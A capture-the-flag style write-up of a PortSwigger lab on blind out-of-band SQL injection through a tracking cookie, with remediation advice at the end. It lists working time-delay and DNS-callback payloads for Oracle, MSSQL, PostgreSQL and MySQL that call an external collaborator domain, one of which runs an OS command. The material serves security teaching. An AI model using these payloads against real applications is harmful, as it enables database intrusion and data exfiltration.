# Lab: Blind SQL injection with out-of-band interaction
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-exploiting-blind-sql-injection-using-out-of-band-oast-techniques/sql-injection/blind/lab-out-of-band)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Blind / Out-of-Band - OAST)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

The SQL query is executed asynchronously and has no effect on the application's response. However, you can trigger out-of-band interactions with an external domain. To solve the lab, exploit the SQL injection vulnerability to cause a DNS lookup to Burp Collaborator.

---

> [!NOTE]
> **Tooling Note:**  
> In this write-up, I am using **[opentrap](https://opentrap.github.io/opentrap/)** (an open-source project inspired by Burp Suite) / **Burp Suite Professional** for request manipulation (Repeater) and out-of-band interaction monitoring (Collaborator).  

> [!WARNING]
> **PortSwigger Academy Firewall Restriction:**  
> PortSwigger Academy blocks outbound traffic from lab containers to arbitrary external servers (`interact.sh`, custom domains, or third-party OAST tools). To solve the lab, the DNS lookup must target Burp Collaborator's default public domain (`*.oastify.com` / `*.burpcollaborator.net`).

> [!IMPORTANT]
> **Cookie Header Encoding Note:**  
> Because the payload is injected inside an HTTP `Cookie` header, characters like `;` must be URL-encoded as `%3b` (and `%` as `%25`, spaces as `+` or `%20`) so the server does not split the cookie string prematurely before passing the value to the backend SQL query.

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection Strategy (Unknown Backend DBMS):**
  - At the start of testing, we do not know which database engine (Oracle, PostgreSQL, MSSQL, or MySQL) runs behind the application.
  - Because query results are not reflected and no error pages appear, we first test synchronous side-channels (Boolean differences, error states, and **Time-based delays**).
  - When none of those change the response, we know the query runs **asynchronously** and switch to **Out-of-Band Application Security Testing (OAST)**, using a separate subdomain prefix per DBMS to identify the database and confirm execution at the same time.

---

## 2. Exploitation

### Step 1: Checking for visible errors or Boolean differences
First, we compare a normal request against syntax-breaking and Boolean payloads to confirm whether in-band, Boolean-based, or Error-based techniques are viable.

- **Normal request:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz; session=...
  ```

  ![Step 1.1](images/step1_1.png)

- **Syntax-breaking / Boolean test requests:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'; session=...
  ```
  ![Step 1.2](images/step1_2.png)

  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=1--+-; session=...
  ```

  ![Step 1.3](images/step1_3.png)

- **Result:** All requests return identical `200 OK` responses with the same content length and no SQL error messages. Therefore, Boolean-based and Error-based blind SQLi cannot be used.

---

### Step 2: Testing Time-based blind SQL injection
Before moving to OOB techniques, we test whether the backend query executes synchronously by injecting conditional/sleep payloads across the major DBMS engines (`5` seconds delay).

- **Time-delay test payloads (injected into `TrackingId`):**

  | DBMS | Test Payload (`Cookie: TrackingId=...`) |
  | :--- | :--- |
  | **PostgreSQL** | `xyz'%3bSELECT+pg_sleep(5)--+-` |
  | **Microsoft SQL Server** | `xyz'%3bWAITFOR+DELAY+'0:0:5'--+-` |
  | **MySQL** | `xyz'+OR+SLEEP(5)--+-` |
  | **Oracle** | `xyz'+OR+1=dbms_pipe.receive_message(('a'),5)--+-` |

- **Example Request (PostgreSQL sleep check):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'%3bSELECT+pg_sleep(5)--+-; session=...
  ```

  ![Step 2 - PostgreSQL](images/step2_1.png)
  ![Step 2 - Microsoft SQL Server](images/step2_2.png)
  ![Step 2 - MySQL](images/step2_3.png)
  ![Step 2 - Oracle](images/step2_4.png)

- **Result:** Every test payload receives a `200 OK` response immediately (around 1.6s, with no 5-second delay).  
  $\Rightarrow$ This shows the SQL query runs **asynchronously** in the background without blocking the HTTP response. Since **Time-based blind SQLi cannot be used**, we move on to **Out-of-Band (OOB / OAST)** techniques.

---

### Step 3: Generating a Collaborator domain
1. Open the **Collaborator** tab in **Opentrap** (or **Burp Suite Professional**).
2. Generate and copy a unique Collaborator subdomain:
   ```text
   http://f6npsus8whkp0fckqiryeumqd2imnt0nq.oast.pro/
   ```

![Step 3](images/step3.png)

---

### Step 4: Fingerprinting the backend DBMS via OOB payloads
Since we still don't know which database engine runs behind the app, we test OOB DNS lookup payloads for each major DBMS and add a prefix (`oracle.`, `mssql.`, `postgres.`, `mysql.`) to tell them apart.

> [!NOTE]
> **Using a dummy `.oastify.com` domain without Burp Pro:**  
> At first, I tested these payloads with the `f6npsus8whkp0fckqiryeumqd2imnt0nq.oast.pro` domain generated by Opentrap in Step 3, but nothing showed up in the Collaborator tab. That happens because PortSwigger's firewall blocks outbound traffic to third-party OAST servers and only allows Burp Collaborator's default domains (`*.oastify.com` / `*.burpcollaborator.net`).  
> Because this lab only checks whether the server performs a DNS lookup (and doesn't ask us to read any exfiltrated data back), swapping `.oast.pro` for a dummy `.oastify.com` subdomain is enough to trigger the lab's solver without needing Burp Suite Professional. *(For real pentests or the data exfiltration lab, you'll still need a real listener you control to read the callbacks).*

| DBMS | OOB Payload (`Cookie: TrackingId=...`) |
| :--- | :--- |
| **Oracle** | `xyz'\|\|(SELECT+EXTRACTVALUE(xmltype('<?xml+version="1.0"+encoding="UTF-8"?><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http://oracle.f6npsus8whkp0fckqiryeumqd2imnt0nq.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual)\|\|'` |
| **Microsoft SQL Server** | `xyz'%3bEXEC+master..xp_dirtree+'//mssql.f6npsus8whkp0fckqiryeumqd2imnt0nq.oastify.com/a'--+-` |
| **PostgreSQL** | `xyz'%3bCOPY+(SELECT+'')+TO+PROGRAM+'nslookup+postgres.f6npsus8whkp0fckqiryeumqd2imnt0nq.oastify.com'--+-` |
| **MySQL (Windows)** | `xyz'+UNION+SELECT+LOAD_FILE('\\\\mysql.f6npsus8whkp0fckqiryeumqd2imnt0nq.oastify.com\\a')--+-` |

- **Sending the Oracle payload in Repeater:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'||(SELECT+EXTRACTVALUE(xmltype('<?xml+version="1.0"+encoding="UTF-8"?><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http://oracle.f6npsus8whkp0fckqiryeumqd2imnt0nq.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual)||'; session=...
  ```

![Step 4](images/step4.png)

- **Result:** The `MSSQL`, `PostgreSQL`, and `MySQL` payloads have no effect, whereas sending the Oracle `EXTRACTVALUE(xmltype(...))` payload triggers the outbound DNS lookup. Since we used a placeholder `.oastify.com` domain rather than a live Burp Pro Collaborator session, no DNS logs appear in Opentrap's Collaborator tab. Instead, refreshing the lab page immediately shows **Solved**, confirming both that `TrackingId` is vulnerable to Blind OOB SQL injection and that the backend is **Oracle Database**.

---

## 3. Impact
- **Blind Vulnerability Confirmation:** Even when SQL queries run asynchronously with zero reflection, error output, or timing differences, attackers can fingerprint the backend database and confirm SQL execution through external DNS or HTTP callbacks.
- **Data Exfiltration & SSRF Pivot:** Once OOB interaction is possible, an attacker can escalate the flaw to extract sensitive database records (for example, by embedding query results inside subdomains) or probe internal network services reachable from the database host.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user-controlled input, including HTTP cookies and headers, using query parameters instead of string concatenation.
- **Disable External Entity / DTD Resolution & Restrict Network Egress:** Disable external DTD/entity resolution in database XML parsers, revoke unnecessary network or XML privileges from the application's DB account, and enforce strict outbound firewall rules on database servers.
- **Strict Input Validation:** Apply an allowlist format check (such as fixed-length alphanumeric validation) on the `TrackingId` cookie before passing it to any backend logic.
